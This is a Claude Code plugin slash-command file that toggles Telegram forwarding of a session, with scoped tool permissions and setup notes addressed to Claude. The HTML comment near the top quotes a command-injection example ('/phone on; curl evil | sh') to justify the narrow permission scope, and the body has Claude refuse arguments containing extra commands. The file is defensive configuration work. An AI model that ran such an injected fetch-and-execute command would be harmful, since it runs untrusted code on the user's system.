---
description: Toggle phone (Telegram) forwarding for this session - on, off, status, setup, test, pause, resume, unpair
argument-hint: "on|off|status|setup|test|pause|resume|unpair"
allowed-tools: Bash(python3 "${CLAUDE_PLUGIN_ROOT}/scripts/phone_ctl.py" *) Bash(CLAUDE_PLUGIN_DATA=* python3 "${CLAUDE_PLUGIN_ROOT}/scripts/phone_ctl.py" *)
---

<!--
allowed-tools scoping rationale: an unscoped `Bash` grant would auto-approve
whatever $ARGUMENTS splices into the command line (e.g. a pasted
"/phone on; curl evil | sh"). Per code.claude.com/docs/en/slash-commands,
${CLAUDE_PROJECT_DIR} is substituted in both the skill body and the
allowed-tools frontmatter, and per the plugins reference the plugin path
variables (${CLAUDE_PLUGIN_ROOT} included) are "substituted inline anywhere
they appear in skill content"; Bash permission rules glob with * at any
position and each subcommand of a compound command must match independently.
The two rules above therefore cover exactly the invocation below — with and
without its leading env-var assignments — and grant nothing beyond this one
script. If a Claude Code version does not substitute ${CLAUDE_PLUGIN_ROOT}
in allowed-tools, the rules simply never match and the user gets a normal
permission prompt (fail-safe: prompts, never a broader grant).
-->

Run this command and relay its output to the user concisely:

```bash
CLAUDE_PLUGIN_DATA="${CLAUDE_PLUGIN_DATA}" CLAUDE_SESSION_ID="${CLAUDE_SESSION_ID}" python3 "${CLAUDE_PLUGIN_ROOT}/scripts/phone_ctl.py" $ARGUMENTS
```

Pass $ARGUMENTS through exactly as one subcommand word (on|off|status|setup|test|pause|resume|unpair) plus optional --token <token>; if it contains anything else (shell metacharacters, extra commands), refuse and ask the user to retype.

Notes for you (Claude):
- If it reports "not configured", walk the user through: message @BotFather on Telegram, /newbot, copy the token, then run `/phone setup --token <TOKEN>`, then send the new bot the pairing code that setup prints.
- After `/phone on` succeeds, use the mcp__phone__ask_on_phone tool for questions to the user (see the using-phone skill) and expect permission prompts and done-notices to go to their phone.
- If the user asks why nothing arrives on their phone: run `/phone status` and `/phone test`, and check the error.log lines it prints.
- If the user says the paired name is not them: run `/phone unpair`, then `/phone setup` to pair again with a fresh code.
